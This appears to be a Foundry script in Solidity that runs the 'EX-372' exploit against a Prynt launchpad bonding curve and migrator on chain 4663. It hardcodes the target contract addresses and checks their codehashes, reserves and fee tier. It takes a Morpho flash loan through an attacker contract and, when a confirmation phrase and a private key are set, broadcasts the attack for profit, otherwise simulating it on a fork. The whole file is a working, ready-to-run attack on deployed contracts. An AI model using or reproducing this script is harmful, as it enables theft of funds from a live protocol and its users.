// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {PryntMigratorAttacker} from "../src/PryntMigratorAttacker.sol";

interface Vm {
    function envOr(string calldata name, uint256 defaultValue) external returns (uint256);
    function envOr(string calldata name, string calldata defaultValue) external returns (string memory);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}
interface IERC20 { function balanceOf(address) external view returns (uint256); }
interface ICurveView {
    function complete() external view returns (bool);
    function migrated() external view returns (bool);
    function getRealReserves() external view returns (uint256, uint256);
}
interface IUniFactoryView { function getPair(address,address) external view returns (address); }
interface IFeeManagerView { function feeRates(address,uint256) external view returns (uint16,uint16); }

/// @title EX-372 Prynt migration exploit — guarded Foundry script (dry-run default)
/// @notice Reads PRIVATE_KEY only from env and only broadcasts when CONFIRM_BROADCAST is exactly
///         YES_I_UNDERSTAND_EX372_GO. Without confirmation it simulates the full exploit on a local
///         fork of --rpc-url and broadcasts nothing.
contract AttackPrynt {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant LOG = 0x000000000000000000636F6e736F6c652e6c6f67;

    address constant CURVE   = 0xc0c5f6D32B9841b76B63FC10d0Ea82DBf84f8225;
    address constant TOKEN   = 0xA8ffc8eF61c43569166C877fc6A385c0e82c38f5;
    address constant WETH    = 0x0Bd7D308f8E1639FAb988df18A8011f41EAcAD73;
    address constant MORPHO  = 0x9D53d5E3bd5E8d4Cbfa6DB1ca238AEA02E651010;
    address constant FACTORY = 0x5c0cdFA92C6645b6ee83e686598DbC29260F885d; // v1 launchpad factory
    address constant UNI_FACTORY = 0x8bcEaA40B9AcdfAedF85AdF4FF01F5Ad6517937f;
    address constant CURVE_IMPL = 0xf5E047f67437e2368bFdc5235B4b09958Fd52aB9;
    address constant FEE_MANAGER = 0x181e56B1d5BBf2A17089e4aAa576EAeCEeE1Ee40;
    address constant MIGRATOR = 0xdA642b73787aEAe0EE539f4eaae46748E7cADeAE;
    address constant ROUTER = 0x89e5DB8B5aA49aA85AC63f691524311AEB649eba;
    address constant TOKEN_IMPL = 0x179e0a8f8DFF93eA421D21BC9c2CA777AfeAC68a;

    bytes32 constant H_CURVE_IMPL = 0xb279fe5ed300b7e78a3360d9c796e370a30baff1e87eb93228434e62e9ba4bd9;
    bytes32 constant H_MIGRATOR = 0xd13d6fa44a05908b84cde4dac6fbc9bf386c9cc79fd4a688ade06bfd2cb1dd5f;
    bytes32 constant H_ROUTER = 0xbd55ea26b2f8d42a8ff151511cef92a326a9817686899fe96a8a8f81ee7fc55e;
    bytes32 constant H_WETH = 0x5706be52f64875fee65a2cec0d80e47a23d8793cbe85d214b48445e2d05f5353;
    bytes32 constant H_MORPHO = 0x753b54fdb48c87c9c1ba1dcc3a330faac1a401a3bd23b43104b7b92409ecb424;
    bytes32 constant H_TOKEN_IMPL = 0x042fed06b4521888e4ae0bb5310995bf4fa24e2008d0f03c5a4c4bd5c6840699;
    bytes32 constant CONFIRM_HASH = keccak256("YES_I_UNDERSTAND_EX372_GO");

    receive() external payable {}

    function _log(string memory s) internal view {
        (bool ok,) = LOG.staticcall(abi.encodeWithSignature("log(string)", s));
        ok;
    }
    function _logU(string memory s, uint256 v) internal view {
        (bool ok,) = LOG.staticcall(abi.encodeWithSignature("log(string,uint256)", s, v));
        ok;
    }

    function _net(uint256 realEth, uint256 realTok) internal pure returns (uint256 net) {
        uint256 vEth = realEth + 1.5 ether;
        uint256 vTok = realTok + 279_900_000e18;
        uint256 curveIn = (realTok * vEth + (vTok - realTok) - 1) / (vTok - realTok);
        uint256 ethIn = (curveIn * 10000 + 9899) / 9900;
        while (ethIn - (ethIn * 100) / 10000 < curveIn) ethIn++;
        while (ethIn > 0 && (ethIn - 1) - ((ethIn - 1) * 100) / 10000 >= curveIn) ethIn--;
        uint256 fee = ethIn - curveIn;
        net = realEth > fee ? realEth - fee : 0;
    }

    function run() external {
        require(block.chainid == 4663, "ABORT: wrong chain id (want 4663)");
        require(keccak256(CURVE_IMPL.code) == H_CURVE_IMPL, "ABORT: curve impl codehash changed");
        require(keccak256(MIGRATOR.code) == H_MIGRATOR, "ABORT: migrator codehash changed");
        require(keccak256(ROUTER.code) == H_ROUTER, "ABORT: router codehash changed");
        require(keccak256(WETH.code) == H_WETH, "ABORT: WETH codehash changed");
        require(keccak256(MORPHO.code) == H_MORPHO, "ABORT: Morpho codehash changed");
        require(keccak256(TOKEN_IMPL.code) == H_TOKEN_IMPL, "ABORT: LaunchToken impl codehash changed");
        require(ICurveView(CURVE).complete() == false && ICurveView(CURVE).migrated() == false, "ABORT: curve closed/migrated");
        require(IUniFactoryView(UNI_FACTORY).getPair(TOKEN, WETH) == address(0), "ABORT: canonical pair exists");
        (uint256 realEth, uint256 realTok) = ICurveView(CURVE).getRealReserves();
        uint256 vEth = realEth + 1.5 ether;
        uint256 vTok = realTok + 279_900_000e18;
        uint256 mcap = vEth * 1_000_000_000e18 / vTok;
        (uint16 tradeBps,) = IFeeManagerView(FEE_MANAGER).feeRates(TOKEN, mcap);
        require(tradeBps == 100, "ABORT: fee tier changed from 100 bps");
        require(_net(realEth, realTok) >= 0.005 ether, "ABORT: expected net below 0.005 ETH");

        uint256 flashAssets = vm.envOr("FLASH_ASSETS_WEI", uint256(4.35 ether));
        uint256 seedEth = vm.envOr("SEED_ETH_WEI", uint256(0.1 ether));
        require(seedEth >= 0.0001 ether && seedEth <= 1 ether, "ABORT: bad seed");
        require(flashAssets >= seedEth + 4.243 ether && flashAssets <= 10 ether, "ABORT: bad flash amount");
        require(IERC20(WETH).balanceOf(MORPHO) >= flashAssets, "ABORT: insufficient Morpho WETH liquidity");

        string memory confirm = vm.envOr("CONFIRM_BROADCAST", string(""));
        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        _logU("PREFLIGHT_OK_curve_realEth_wei", realEth);
        _logU("PREFLIGHT_OK_curve_realTok_wei", realTok);
        _logU("PREFLIGHT_expected_gross_net_wei", _net(realEth, realTok));
        _logU("PREFLIGHT_morpho_weth_wei", IERC20(WETH).balanceOf(MORPHO));

        if (keccak256(bytes(confirm)) == CONFIRM_HASH && pk != 0) {
            _log("BROADCAST ARM: CONFIRM_BROADCAST accepted; deploying and attacking.");
            vm.startBroadcast(pk);
            PryntMigratorAttacker attacker = new PryntMigratorAttacker();
            uint256 profit = attacker.attack(flashAssets, seedEth);
            vm.stopBroadcast();
            _logU("BROADCAST_DONE_profit_wei", profit);
        } else {
            // Local fork simulation of the exact deployment + atomic flashloan attack; nothing is broadcast.
            uint256 beforeBal = address(this).balance;
            PryntMigratorAttacker sim = new PryntMigratorAttacker();
            uint256 profit = sim.attack(flashAssets, seedEth);
            require(address(this).balance - beforeBal == profit, "sim profit mismatch");
            _logU("DRY_RUN_PROFIT_WEI", profit);
            _log("DRY_RUN OK: full exploit simulated on fork; NO transaction broadcast.");
        }
    }
}
